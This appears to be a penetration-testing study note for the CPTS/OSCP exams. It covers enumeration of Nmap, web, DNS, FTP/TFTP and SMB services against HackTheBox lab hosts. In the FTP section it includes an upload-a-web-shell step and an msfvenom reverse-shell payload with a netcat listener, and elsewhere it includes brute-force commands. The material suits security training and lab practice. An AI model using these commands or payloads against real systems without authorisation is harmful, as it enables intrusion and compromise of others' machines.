# 03a — Enumeration

Related: [[searchsploit]] · [[impacket]] · [[reporting]]

Enumeration means pulling as much information as possible out of every service you find. The pattern never changes: **Nmap tells you what's open → you run the service-specific tool → whatever you find (users, versions, files, creds) feeds the next step.**

## Contents

- [[#Nmap|Nmap]]
- [[#Web (80 / 443 / 8080 / 8443)|Web — 80 / 443 / 8080 / 8443]]
- [[#DNS (53)|DNS — 53]]
- [[#File Services|File Services]] — [[#FTP (21) / TFTP (69/udp)|FTP / TFTP]] · [[#SMB (445 / 139) + RPC|SMB + RPC]] · [[#NFS (111 / 2049)|NFS]] · [[#Rsync (873)|Rsync]]
- [[#Remote Access|Remote Access]] — [[#SSH (22)|SSH]] · [[#R-Services (512 / 513 / 514)|R-Services]] · [[#RDP (3389)|RDP]] · [[#WinRM (5985 / 5986)|WinRM]] · [[#WMI (135)|WMI]]
- [[#Email (25 / 110 / 143 / 465 / 587 / 993 / 995)|Email]] — [[#SMTP (25 / 465 / 587)|SMTP]] · [[#POP3 / IMAP (110 / 143 / 993 / 995)|POP3 / IMAP]]
- [[#SNMP (161/UDP · traps 162/UDP)|SNMP — 161/udp]]
- [[#IPMI (623/UDP)|IPMI — 623/udp]]
- [[#LDAP (389 / 636)|LDAP — 389 / 636]]
- [[#Databases|Databases]] — [[#MySQL (3306)|MySQL]] · [[#MSSQL (1433)|MSSQL]] · [[#Oracle TNS (1521)|Oracle TNS]] · [[#Redis (6379) / MongoDB (27017)|Redis / MongoDB]]
- [[#Internal Services — Ports You Can Only See From Inside|Internal Services (localhost-only)]]
- [[#Quick Reference — Port → First Step|Quick Reference — Port → First Step]]
- [[#Exam Tips (CPTS / OSCP)|Exam Tips]]

> **Before you start**
> 
> - **Working inside msfconsole?** Most services below have auxiliary-scanner equivalents → [[metasploit_enumeration]]. ⚠️ **OSCP: auxiliary modules count toward the one-machine Metasploit limit** — learn the standalone tools here first.
> - **Web ports open?** Full web methodology → [[web_enumeration]].
> - **Active Directory (88/389/445 together on one host)?** → [[0.3 enumeration]].

> **📚 Sources to keep open**
> 
> - HackTricks — search _"Pentesting <service>"_ (e.g. _Pentesting SMB_, _Pentesting SNMP_) for a per-port checklist: [book.hacktricks.wiki](https://book.hacktricks.wiki/)
> - Nmap reference guide — [nmap.org/book/man.html](https://nmap.org/book/man.html)

> **Wordlist paths:** Kali installs SecLists at `/usr/share/seclists/` (`sudo apt install seclists`). Some HTB/Pwnbox images use `/usr/share/wordlists/seclists/` — check with `ls` and adjust.

---

## Nmap

Full flag reference → [[nmap]]. Run Nmap with `sudo`: as root its default is the fast **SYN scan** (`-sS`); without root it falls back to the slower, noisier **connect scan** (`-sT`).

### Standard Workflow

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# 0. Given a range, not a single IP? Find live hosts first
sudo nmap -sn 10.129.2.0/24 -oA hosts
#   none/few answer? ping may be blocked → probe common ports instead:
sudo nmap -sn -PS22,80,135,443,445,3389 -PA80 10.129.2.0/24 -oA hosts

# 1. Every TCP port — common-port scans miss services on odd ports
sudo nmap -p- --min-rate 1000 -T4 -oA ports <target>
#   "Host seems down" or 0 open ports? → the host blocks ping (typical for Windows): add -Pn
sudo nmap -p- --min-rate 1000 -T4 -Pn -oA ports <target>
#   pull the open ports into a comma list:
ports=$(grep -oP '\d+/open' ports.gnmap | cut -d/ -f1 | paste -sd,); echo $ports

# 2. Scripts + versions on ONLY those ports (add -Pn again if step 1 needed it)
sudo nmap -sC -sV -p $ports -oA services <target>
#   want the OS guess too? -A = -sC -sV -O --traceroute (OS info only, NOT more ports)
sudo nmap -A -p $ports -oA services <target>

# 3. UDP top ports — slow, but SNMP/DNS/TFTP/IPMI live here (run it while you work on TCP)
sudo nmap -sU --top-ports 100 -oA udp <target>

# 4. Odd results? (filtered · tcpwrapped · "?" / unknown service)
sudo nmap -sV --version-intensity 9 -p <port> <target>   # try harder to identify the service
nc -nv <target> <port>                                   # read the banner yourself
#   filtered ports → playbook in [[nmap]] §5

# 5. Known-vuln check on interesting services (NSE "vuln" category)
sudo nmap -sV --script vuln -p <port> -oA vuln <target>
```

> **Exam order:** start step 1 straight away, and start UDP (step 3) in a second terminal while you enumerate the first TCP results. **Through a pivot / SOCKS proxy (CPTS)** use `-sT -Pn`: SYN and ping scans don't pass through a proxy. **OSCP:** Nmap and its scripts are fine. Read what a `vuln` script reports and **confirm it by hand**: a script result alone isn't proof.

|Flag|Meaning|
|---|---|
|`-sn`|Host discovery only, no port scan|
|`-p-`|All 65,535 ports (`-p 22,80` = list · `-p 1-1000` = range · `--top-ports 10` · `-F` = top 100)|
|`-sC`|Default NSE scripts (safe, informative) — `--script <name>` or `<category>` for others, see [[nmap]]|
|`-sV`|Probe services to identify name + version|
|`-A`|`-sC -sV -O --traceroute` in one — noisier, slower|
|`-oA <name>`|Save normal, grepable and XML output at once — **always do this** (report evidence)|
|`-T4` / `--min-rate`|Speed. `-T5` drops packets on slow links and gives wrong results|

> **Default with no `-p`:** the **top 1,000** TCP ports. That's why `-p-` matters — a service on port 8443 or 50000 won't show up otherwise.

### Reading the Results

Port states (`open` / `closed` / `filtered` / `open|filtered`…), how SYN, connect and UDP scans decide them, spotting a firewall that drops vs rejects, and `--packet-trace` troubleshooting → [[nmap]].

The three you act on:

- **`open`** → enumerate it (sections below).
- **`filtered`** → a firewall is in the way — **not** "nothing there". Work the step-by-step playbook in [[nmap]] §5: packet-trace the port → ACK scan → source port 53 → `ncat --source-port`.
- **`open|filtered`** (mostly UDP) → no reply; rerun with `-sU -sV`, then probe with the service's own tool (`dig` for 53, `onesixtyone` for 161) — also in [[nmap]] §5.
- **`tcpwrapped`** → connection accepted then cut; grab the banner by hand with `ncat` — [[nmap]] §5.

### After Nmap — Known Exploits

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
searchsploit <service> <version>        # e.g. searchsploit vsftpd 2.3.4
searchsploit -x <id>                    # read it in the terminal
searchsploit -m <id>                    # copy it to the current dir — READ before running
```

---

## Web (80 / 443 / 8080 / 8443)

Full methodology (manual checks, vhosts/subdomains, what to look for) → [[web_enumeration]] · flag reference → [[gobuster]] · [[ffuf]].

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# 1. Manual quick wins first
curl -I http://<target>                  # headers: server, language, versions
curl http://<target>/robots.txt          # "disallowed" paths = interesting paths
whatweb http://<target>                  # tech-stack fingerprint

# 2. Vulnerability sweep in the background
nikto -h http://<target>

# 3. Directory/file brute force — pick extensions to match the stack
gobuster dir -u http://<target> \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -x php,html,txt,bak,zip,old,conf,env,log,sql \
  -t 50 -o gobuster.txt

# 4. Recursive / deeper when needed
feroxbuster -u http://<target> \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
```

|Stack (from headers/whatweb)|`-x` extensions|
|---|---|
|Linux / Apache / PHP|`php,html,txt,bak,zip,old,conf,env,log,sql`|
|Windows / IIS|`asp,aspx,html,txt,bak,zip,config,old`|
|Java / Tomcat|`jsp,jspx,html,txt,bak,zip,xml,war`|
|Unknown / stuck|add `json,ini,cfg,py,rb,xml` — slower, wider net|

> **Multi-line commands need `\` at the end of each line** — without it the shell runs the first line alone and treats the rest as separate (broken) commands.

---

## DNS (53)

DNS turns names into IPs, and it also lists a domain's mail servers, name servers and other hosts. For you, a DNS server is a **map of the network**: hostnames (`dc1`, `vpn`, `wsus`, `dev`…) and their IPs, often including internal ones you can't otherwise see.

- **53/udp** — normal lookups.
- **53/tcp** — zone transfers (and large answers). **`53/tcp open` is your cue to try a zone transfer.**

|Record|Returns|Why you care|
|---|---|---|
|`A` / `AAAA`|IPv4 / IPv6 address|New targets|
|`CNAME`|Alias → another name|Several names on one host = vhosts. An alias pointing to an **old or external** host (`dev → oldserver.example.net`, a cloud bucket) can lead to forgotten systems, or a subdomain takeover if that target no longer exists|
|`MX`|Mail servers|Mail targets (SMTP/IMAP)|
|`NS`|Name servers for the domain|More DNS servers to query|
|`TXT`|Free text: SPF, verification tokens|SPF lists the org's mail IPs. Verification tokens name the services they use: `MS=` (Microsoft 365), `google-site-verification`, `atlassian-domain-verification`, `1password…` → phishing pretexts, password-manager / SSO targets|
|`SOA`|Zone info + admin email (`root.inlanefreight.htb.` = `root@inlanefreight.htb`)|Admin username / email format|
|`PTR`|IP → name (reverse lookup)|Names for IPs you found by scanning|
|`SRV`|Which **host and port** run a service (`_service._protocol.domain`)|**Active Directory:** domain controllers publish `_ldap._tcp.dc._msdcs.<domain>` and `_kerberos._tcp.<domain>`, so SRV lookups find the DCs|

**`dig` syntax:** `dig <type> <name> @<dns-server>` — always give **`@<target>`**, otherwise you're asking your own resolver, not the target.

#### dig — options and reading the output

|Command|Does|
|---|---|
|`dig <domain> @<srv>`|A record (the default)|
|`dig <type> <domain> @<srv>`|Any record type: `A` `AAAA` `MX` `NS` `TXT` `CNAME` `SOA` `SRV`|
|`dig -x <IP> @<srv>`|Reverse lookup (PTR): IP → name|
|`dig +short …`|Only the answer (IPs/names). Good for scripts|
|`dig +noall +answer …`|Only the answer section, still with TTL and type|
|`dig +trace <domain>`|Follow the chain root → TLD → authoritative (public domains only)|
|`dig axfr <domain> @<srv>`|Zone transfer (Step 3)|
|`dig any <domain> @<srv>`|"Everything". Many servers refuse it (RFC 8482): query types one by one instead|

```
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 16449     ← status: did it work?
;; flags: qr aa rd; QUERY: 1, ANSWER: 1, AUTHORITY: 0, ...    ← aa = authoritative answer
;; WARNING: recursion requested but not available            ← server only answers for its OWN zones

;; ANSWER SECTION:
app.inlanefreight.htb.  604800  IN  A  10.129.18.15          ← name · TTL (seconds cached) · type · value

;; SERVER: 10.129.14.128#53(10.129.14.128) (UDP)              ← WHO answered — check it's the target
```

|You see|Means|
|---|---|
|`status: NOERROR` + answers|Found|
|`status: NOERROR`, `ANSWER: 0`|The name exists, but has no record of **that type**. Try another type|
|`status: NXDOMAIN`|The name doesn't exist|
|`status: REFUSED`|The server won't answer you (not its zone, or you're not allowed)|
|`status: SERVFAIL`|The server failed to get an answer (broken zone, upstream unreachable)|
|flag **`aa`**|Answer straight from the **authoritative** server, not a cached copy|
|`recursion requested but not available`|Normal for a target's own DNS server: it only knows its own zones, so don't ask it about google.com|
|`SERVER:` shows **your** resolver's IP|You forgot `@<target>`, so you're asking the wrong server|
|`connection timed out; no servers could be reached`|53/udp blocked or wrong IP. Try TCP: `dig +tcp …`|

**Other DNS tools:**

|Tool|Use it for|
|---|---|
|`host <domain> <srv>` · `host -t mx <domain> <srv>`|Quick lookups, short output|
|`nslookup <domain> <srv>`|Same; also the tool that exists on **Windows** targets: `nslookup -type=srv _ldap._tcp.dc._msdcs.<domain>`|
|`dnsenum` · `dnsrecon`|Automated: records + AXFR attempt + subdomain brute force (Step 4)|
|`fierce --domain <domain> --dns-servers <srv>`|Subdomain brute force with **wildcard detection** (spots servers that answer every name)|
|theHarvester / online services|Passive sources → [[recon\|02-RECON]]|

#### Step 1 — Find the domain name

You need it before anything else. Sources: Nmap output (SSL certificates, `smb-os-discovery`, `rdp-ntlm-info`), web pages, email addresses, or ask the server itself:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
dig -x <target> @<target>             # PTR: the server's own name (e.g. ns.inlanefreight.htb)
nxc smb <target>                      # (domain:…) in the banner, if SMB is open
```

#### Step 2 — Basic queries

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
dig ns   inlanefreight.htb @<target>      # other name servers → query/transfer from each too
dig soa  inlanefreight.htb @<target>      # admin contact
dig any  inlanefreight.htb @<target>      # everything it's willing to show (not the full zone)
dig mx   inlanefreight.htb @<target>
dig txt  inlanefreight.htb @<target>
dig CH TXT version.bind @<target>          # server software/version (if not hidden)
dig srv _ldap._tcp.dc._msdcs.inlanefreight.htb @<target>   # AD domain controllers (host + port)
```

> **Correction to the HTB text:** HTB's version query `dig CH TXT version.bind 10.129.120.85` is missing the `@`. Without it, `dig` treats the IP as a second name to look up and asks **your** resolver. Use `dig CH TXT version.bind @10.129.120.85`.

#### Step 3 — Zone transfer (AXFR) — the big win

A zone transfer is how DNS servers sync their records with each other. If `allow-transfer` is misconfigured (`any`, or a wide subnet), **anyone** can request the **entire zone**: every hostname and IP.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
dig axfr inlanefreight.htb @<target>
```

```
app.inlanefreight.htb.       604800 IN A  10.129.18.15
internal.inlanefreight.htb.  604800 IN A  10.129.1.6     ← a sub-zone: transfer THAT too
mail1.inlanefreight.htb.     604800 IN A  10.129.18.201
```

**Try AXFR on every zone you discover** !, and against **every name server** from `dig ns`. Sub-zones often hold the internal hosts:

```bash
dig axfr internal.inlanefreight.htb @<target>
#   dc1.internal.inlanefreight.htb.  A 10.129.34.16    ← domain controllers
#   vpn / ws1 / ws2 / wsus …                           ← internal infrastructure
```

> **Which IP goes after `@`?** Always the **DNS server you're asking** — normally your original target (the host with port 53 open). Only the **zone name** changes (`inlanefreight.htb` → `internal.inlanefreight.htb`). The IPs in the answers (`internal…` → `10.129.1.6`) are just host addresses, not DNS servers — don't send DNS queries to them. The one exception: name servers listed by `dig ns` (e.g. `ns.inlanefreight.htb` → `10.129.34.136`) are DNS servers too, so if one is **reachable and in scope**, repeat the queries with `@` that IP.

`Transfer failed` / `; Transfer failed.` = transfers are restricted for that zone → move to Step 4.

#### Step 4 — Brute-force subdomains (when AXFR fails)

Take a wordlist of likely names (`dev`, `vpn`, `mail`…), ask the DNS server about `<word>.<domain>` for each one, and keep the ones that resolve.

**Pick the wordlist:**

|Wordlist (`/usr/share/seclists/Discovery/DNS/`)|When|
|---|---|
|`subdomains-top1million-5000.txt`|**Start here.** Quick, catches the common names|
|`subdomains-top1million-20000.txt`|Nothing useful in the first run (HTB's module uses this one)|
|`subdomains-top1million-110000.txt`|Last resort: slow|
|Your own list|Names that match the naming pattern you've seen (`web01`, `web02` → `web03`…) or words from the company's site|

**dnsenum** (also does the basic records + AXFR attempt first):

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# Lab / exam target (its own DNS server, no internet)
dnsenum --dnsserver <target> --threads 10 --noreverse -r \
  -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt inlanefreight.htb

# Public domain (HTB module questions) — system resolver, Google scraping + WHOIS included
dnsenum --enum -r -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt inlanefreight.com
```

|Option|Means|
|---|---|
|`--dnsserver <ip>`|Ask **this** server. Needed for lab targets: your own resolver doesn't know `.htb` names|
|`-f <wordlist>`|Brute-force with this list|
|`-r`|**Recursive**: when it finds `dev.inlanefreight.htb`, it also brute-forces `<word>.dev.inlanefreight.htb`|
|`--threads <n>`|Parallel queries (faster)|
|`--noreverse`|Skip the reverse lookups of whole IP ranges. They're slow, and `dnsrecon -r` (below) does them better|
|`--enum`|Shortcut for `--threads 5 -s 15 -w`: adds **Google scraping** (`-s`) and **WHOIS** (`-w`). Both need internet, so **leave `--enum` out in the exam** (it stalls or errors there)|
|`-o <file>`|Save results as **XML**. For a plain list, pipe through `tee` instead|

Reading the output: the **Host's addresses / Name Servers / Mail Servers** blocks come first, then the **zone transfer attempt** for each name server, then the **Brute forcing with …** block. Every line there is a hit:

```
www.inlanefreight.com.        300   IN   A   134.209.24.248
support.inlanefreight.com.    300   IN   A   134.209.24.248     ← same IP as www = same server → vhosts
```

> **Many names, same IP** = one web server hosting several sites. Add **all** the names to `/etc/hosts` and browse each one. They can be completely different apps.

**Other tools / no tools:**

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# dnsrecon — brute force mode
dnsrecon -d inlanefreight.htb -n <target> -t brt -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt

# fierce — good at spotting wildcard DNS (see below)
fierce --domain inlanefreight.htb --dns-servers <target> --subdomain-file /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt

# Plain bash, nothing to install
for sub in $(cat /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt); do
  ip=$(dig +short $sub.inlanefreight.htb @<target>)
  [ -n "$ip" ] && echo "$sub.inlanefreight.htb $ip"
done | tee subdomains.txt
```

> HTB also lists **amass**, **assetfinder** and **puredns**. amass and assetfinder are mostly **passive** (public sources → [[recon|02-RECON]]). puredns is a very fast brute-forcer for big public domains, but needs extra setup (massdns + a resolver list). For an internal lab DNS server, dnsenum/dnsrecon/fierce are enough.

> **Wildcard DNS:** some servers answer **every** name with the same IP. Then every word "resolves" and the whole wordlist looks valid. Test first with a random name: `dig +short xq7zz3lp.inlanefreight.htb @<target>`. Any answer = wildcard. Ignore results that point to that IP (fierce and dnsenum detect and warn about this).

> Also brute-force **inside** each sub-zone you found (`<word>.internal.inlanefreight.htb`). `-r` in dnsenum does it automatically.

**Reverse sweep** — names for every IP in a range:

```bash
dnsrecon -r 10.129.14.0/24 -n <target>      # PTR lookups across the range
```

#### Step 5 — Use what you found

- **Add the names to `/etc/hosts`** (next subsection). Web servers often serve different sites per hostname (vhosts).
- **Scan new hosts — only if they're in scope.** Zone files often list IPs outside your engagement (cloud, third parties). Check before touching them.
- **`dc1`, `dc2` hostnames** → Active Directory → [[0.3 enumeration]].
- **Names hint at roles:** `vpn`, `mail`, `dev`, `backup`, `wsus`, `jenkins`, `git` are all worth a look.

#### The hosts file — making names work

Your machine can't resolve the target's internal names (`app.inlanefreight.htb`) because no public DNS knows them. The **hosts file** is a local list of `IP → name` that your system checks **before** DNS, so adding a line makes the name work at once, with no restart.

|OS|File|Edit as|
|---|---|---|
|Linux / macOS|`/etc/hosts`|root (`sudo`)|
|Windows|`C:\Windows\System32\drivers\etc\hosts`|Administrator|

Format: `<IP> <name> [more names…]`, one IP per line.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
echo "10.129.18.15  app.inlanefreight.htb inlanefreight.htb dev.inlanefreight.htb" | sudo tee -a /etc/hosts
getent hosts app.inlanefreight.htb        # check it resolves the way your tools will see it
#   10.129.18.15    app.inlanefreight.htb
sudo nano /etc/hosts                      # fix / remove entries (clean up between boxes)
```

> **Why it matters:** web vhosts, Kerberos (AD) and TLS certificates often only work when you connect **by name**. Several names on one IP is normal: one web server, several sites.

> **Traps:**
> 
> - **`dig` and `nslookup` ignore `/etc/hosts`.** They always ask a DNS server. Test with `getent hosts`, `ping` or `curl` instead.
> - **The first matching line wins.** An old entry for the same name from a previous box overrides your new one. Delete stale lines.
> - The target's IP changes when you reset a lab machine. Update the line.

#### BIND config — what to check on a compromised DNS server

BIND9 is the usual Linux DNS server. Configs live in `/etc/bind/` (`named.conf`, `named.conf.local`, `named.conf.options`). **Zone files** (`/etc/bind/db.<domain>`) contain every record in plain text — read them directly instead of brute-forcing.

|Option|Controls|Risky value|
|---|---|---|
|`allow-transfer`|Who may do a zone transfer|`any` or a wide subnet → AXFR for everyone|
|`allow-query`|Who may ask questions|`any` on an internal server|
|`allow-recursion`|Who may use it to resolve _other_ domains|`any` → open resolver (abused for DDoS amplification)|
|`allow-update`|Who may change records|A leaked `rndc-key` / key file lets you add or change records|

> **Report it:** open zone transfers and open recursion are findings in their own right. Remediation: restrict `allow-transfer` to the secondary name servers' IPs and `allow-recursion` to internal clients.

---

## File Services

### FTP (21) / TFTP (69/udp)

FTP is a **cleartext** file-sharing protocol, and it's often set up carelessly: anonymous access, writable folders, folders shared with a web server. Work through the steps below in order.

#### How FTP works (and why `ls` sometimes hangs)

FTP uses **two connections**:

- **Control channel — TCP 21.** You send commands (`USER`, `LIST`, `RETR`), and the server answers with status codes.
- **Data channel.** The actual file listings and file contents. How it's opened depends on the mode:

|Mode|Who opens the data connection|Through VPN / NAT / firewall|
|---|---|---|
|**Active**|The **server** connects back to you (from its port 20)|Often fails — your firewall/NAT blocks the incoming connection|
|**Passive**|**You** connect to a port the server announces|Usually works|

> **Login works but `ls` or `get` hangs, or you get `425 Can't open data connection`?** That's the data channel failing. Type `passive` in the ftp client to toggle the mode and retry. (`200 PORT command successful. Consider using PASV.` means you're in active mode.)

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 21 <target>                  # add -A for OS detection too
sudo nmap -sV -sC -p 21 <target> --script-trace   # show what the scripts send/receive
ls /usr/share/nmap/scripts/ | grep ftp            # all FTP scripts
```

Reading HTB's output:

```
21/tcp open  ftp     vsftpd 2.0.8 or later
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| drwxrwxrwx    4 ftp  ftp   4096 Sep 16 17:57 Clients [NSE: writeable]
| ftp-syst:
|      Logged in as ftp
|      vsFTPd 3.0.3 - secure, fast, stable
```

- **`ftp-anon`** → anonymous login works, and it lists the root folder. **`[NSE: writeable]`** = you can upload there.
- **`ftp-syst`** runs the FTP `STAT` command. Its version (**vsFTPd 3.0.3**) is more precise than the `-sV` guess (_"2.0.8 or later"_) — use that one for `searchsploit`.

|Script|What it does|
|---|---|
|`ftp-anon`|Anonymous login + root listing (in default `-sC`)|
|`ftp-syst`|Server status and exact version (in default `-sC`)|
|`ftp-brute`|Password brute force — check lockout first|
|`ftp-bounce`|Can the server be used to port-scan other hosts?|
|`ftp-vsftpd-backdoor`|vsFTPd **2.3.4** backdoor — ⚠️ actively exploits it (`exploit` category, not for OSCP)|

#### Step 2 — Grab the banner by hand

The `220` banner often names the software, its version, and sometimes the company.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -nv <target> 21
telnet <target> 21

# FTP over TLS ("FTPS") — needs a TLS-capable client
openssl s_client -connect <target>:21 -starttls ftp    # explicit FTPS on port 21
openssl s_client -connect <target>:990                 # implicit FTPS on port 990
```

> **Read the TLS certificate** in the `openssl` output: the `CN` / subject fields often contain the **hostname**, company name and an admin **email** — new vhosts to add to `/etc/hosts`, and usernames to try.

#### Step 3 — Log in (anonymous first)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
ftp <target>
#   Name: anonymous      Password: (blank, or anything)
#   230 Login successful   ← you're in
```

Useful commands inside the `ftp>` prompt:

|Command|What it does|
|---|---|
|`ls` / `ls -la`|List the current folder (`-la` shows hidden files)|
|`ls -R`|**Recursive** listing — the whole tree at once (works if `ls_recurse_enable=YES`)|
|`cd <dir>` / `pwd`|Move around / where am I|
|`get <file>`|Download one file — quote names with spaces: `get "Important Notes.txt"`|
|`prompt` then `mget *`|Download everything in the folder without a y/n prompt per file|
|`put <file>`|Upload a file from your current local folder|
|`binary`|Binary transfer mode — use for anything that isn't plain text (zips, exes, docx)|
|`passive`|Toggle passive mode (fixes hanging transfers)|
|`status`|Show the client's current settings (mode, type, connection)|
|`debug` / `trace`|Show the raw commands sent (`---> LIST`) — see what's really happening|
|`bye` / `exit`|Quit|

> **Listing shows `ftp ftp` instead of numbers in the owner columns?** The server hides real user/group IDs (`hide_ids=YES`), so you can't tell which local account owns the files.

#### Step 4 — Download everything and read it locally

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
wget -m --no-passive ftp://anonymous:anonymous@<target>
#   creates a folder named after the target IP
#   hangs? drop --no-passive (switches to passive mode)
tree <target>
grep -riE "pass|user|key|secret" <target>/
```

> Mirroring everything is fast for you but **noisy** — on a real test it's an obvious alert ("someone downloaded the whole share"). In labs and exams, do it.

Look for: configs, SSH keys, backups, notes with passwords, and **usernames** (in documents, file metadata, folder names).

#### Step 5 — Test whether you can upload

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
touch testupload.txt
ftp <target>
#   ftp> put testupload.txt
#   226 Transfer complete   ← writable
#   ftp> ls
```

An upload alone isn't code execution. It becomes one when:

- the folder is also served by a **web server** → upload a web shell (next subsection);
- the web app has a **file inclusion (LFI)** bug → include your uploaded file;
- or the FTP **log** can be included through LFI — the username you log in with gets written to the log (log poisoning).

#### FTP status codes worth knowing

|Code|Meaning|
|---|---|
|`220`|Service ready — banner|
|`331`|Username OK, send password|
|`230`|Logged in|
|`530`|Login failed|
|`150`|Opening data connection|
|`226`|Transfer complete|
|`425`|Can't open data connection → toggle `passive`|
|`550`|No permission / file not found|

#### Credentials and FTP

- FTP sends passwords in **cleartext**. Any FTP credentials you find (configs, `.netrc`, FileZilla's `sitemanager.xml`) are probably also used on SSH or other services. Try them everywhere.
- With `local_enable=YES` (the default), **real system accounts** can log in to FTP. A working FTP login usually means a working SSH login too.
- Brute force: `hydra -l <user> -P <wordlist> ftp://<target>` — check lockout/fail2ban first → [[credentials]].

#### vsFTPd config — what to check once you have a shell

vsFTPd is the most common Linux FTP server. Its config is `/etc/vsftpd.conf` (`grep -v "^#" /etc/vsftpd.conf` to hide comments).

|Setting|Why it matters to you|
|---|---|
|`anonymous_enable=YES`|Anonymous login allowed|
|`no_anon_password=YES`|Anonymous isn't even asked for a password|
|`anon_upload_enable=YES` / `anon_mkdir_write_enable=YES`|Anonymous can upload / create folders|
|`write_enable=YES`|Allows write commands at all (`STOR`, `DELE`, `MKD`, rename…) — needed for any upload|
|`anon_root=/path`|Where anonymous users land — is it inside a webroot?|
|`local_enable=YES`|System users can log in with their passwords|
|`chroot_local_user=YES`|Users are locked into their home folder (no browsing `/etc`)|
|`hide_ids=YES`|Listings show `ftp` instead of real UIDs/GIDs|
|`ls_recurse_enable=YES`|`ls -R` works|

> **`/etc/ftpusers` is a deny list**, not an allow list: users named there **cannot** log in to FTP, even with the right password. Those accounts still exist on the system, so they're still valid targets for SSH.

#### TFTP (69/udp)

Trivial FTP: **UDP, no authentication, no directory listing**. Access depends only on file permissions. Found mostly on network gear (routers, switches, IP phones) for config files and firmware.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sU -sV -p 69 --script tftp-enum <target>   # tftp-enum guesses common filenames
tftp <target>
#   tftp> get running-config     # you must know (or guess) the filename
#   tftp> put test.txt           # writable?
#   tftp> status / verbose / quit
```

> No listing means you **guess filenames**: device configs (`running-config`, `startup-config`), PXE boot files (`pxelinux.cfg/default`), or names leaked elsewhere. Router configs often hold password hashes and SNMP community strings.

#### FTP + a Web Server on the Same Box — Upload a Shell

If an FTP directory you can **write** to is also the web server's document root, an uploaded script runs when you browse to it.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -p 21,80 <target>           # FTP + IIS? FTP + Apache?
ftp <target>
#   ftp> ls -la                            # wwwroot / inetpub / htdocs / public_html?
#   ftp> put shell.aspx                    # IIS → ASPX.  Apache/Nginx → PHP
curl http://<target>/shell.aspx?cmd=whoami
```

> **Match the language to the web server:** IIS runs `.aspx`/`.asp`, not PHP. Web-shell code and how to upgrade it to a reverse shell → [[shells]]. If you'd rather upload a reverse shell directly, use a **stageless** payload and catch it with netcat (keeps you off Metasploit — OSCP):
> 
> ```bash
> msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f aspx -o shell.aspx
> nc -lvnp 4444
> ```

### SMB (445 / 139) + RPC

SMB is Windows' file- and printer-sharing protocol. **Samba** is the Linux/Unix implementation, so you'll find SMB on both. It's one of the most valuable services to enumerate: an anonymous (**null**) session can hand you shares, files, usernames and the password policy without any credentials.

|Port|What runs there|
|---|---|
|**445/tcp**|SMB directly over TCP — the modern default|
|**139/tcp**|SMB over NetBIOS (older style; Samba usually offers both)|
|137–138/udp|NetBIOS name and datagram services|
|135/tcp|Windows RPC endpoint mapper (separate from SMB)|

Versions that matter to you: **SMBv1** is obsolete and the target of EternalBlue (MS17-010). **SMB signing "not required"** means the host's authentication can be relayed (an AD attack → [[0.2 breaching]]).

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 139,445 <target>
nxc smb <target>                    # one line: OS, hostname, domain, signing, SMBv1
```

```
445/tcp open  netbios-ssn Samba smbd 4.6.2        ← Samba → Linux host; version → searchsploit
|_nbstat: NetBIOS name: HTB                       ← hostname
| smb2-security-mode:
|_    Message signing enabled but not required    ← relayable (report it)
```

Nmap gives little more than the version here, so **move on to the manual tools quickly**. Two follow-ups:

- **Samba version → `searchsploit samba <version>`.** Example: **SambaCry (CVE-2017-7494)** affects Samba 3.5.0 – 4.6.4 (HTB's 4.6.2 is in that range) and gives remote code execution, but only if you also have a **writable share**.
- **Windows host → EternalBlue check:** `sudo nmap -p 445 --script smb-vuln-ms17-010 <target>`.

#### Step 2 — List the shares (null, then guest)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
smbclient -N -L //<target>                        # -N = no password (null session), -L = list
nxc smb <target> -u '' -p '' --shares             # null session + your READ/WRITE per share
nxc smb <target> -u 'guest' -p '' --shares        # guest account (often works when null doesn't)
smbmap -H <target>                                # alternative permission check
```

```
        Sharename       Type      Comment
        print$          Disk      Printer Drivers     ← default
        home            Disk      INFREIGHT Samba
        dev             Disk      DEVenv
        notes           Disk      CheckIT             ← custom shares = interesting
        IPC$            IPC       IPC Service         ← default (used for RPC, not files)
```

> **Tools disagree — always check by hand.** In HTB's example `smbmap` reported `notes` as **NO ACCESS** while `nxc` showed **READ,WRITE**, and connecting with `smbclient` proved nxc right. Never cross a share off based on one tool.

> **Shares ending in `$`** (`C$`, `ADMIN$`) are hidden admin shares: usable only with administrator credentials. `IPC$` and `print$` are defaults and rarely hold files.

#### Step 3 — Connect, look around, download

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
smbclient -N //<target>/notes                     # null session
smbclient //<target>/notes -U '<user>%<pass>'     # with credentials
```

|`smb: \>` command|What it does|
|---|---|
|`ls` / `cd <dir>`|List / change folder|
|`get <file>`|Download one file (quote names with spaces)|
|`recurse ON` → `prompt OFF` → `mget *`|Download **everything** below the current folder|
|`put <file>`|Upload — **test this** to see if the share is writable|
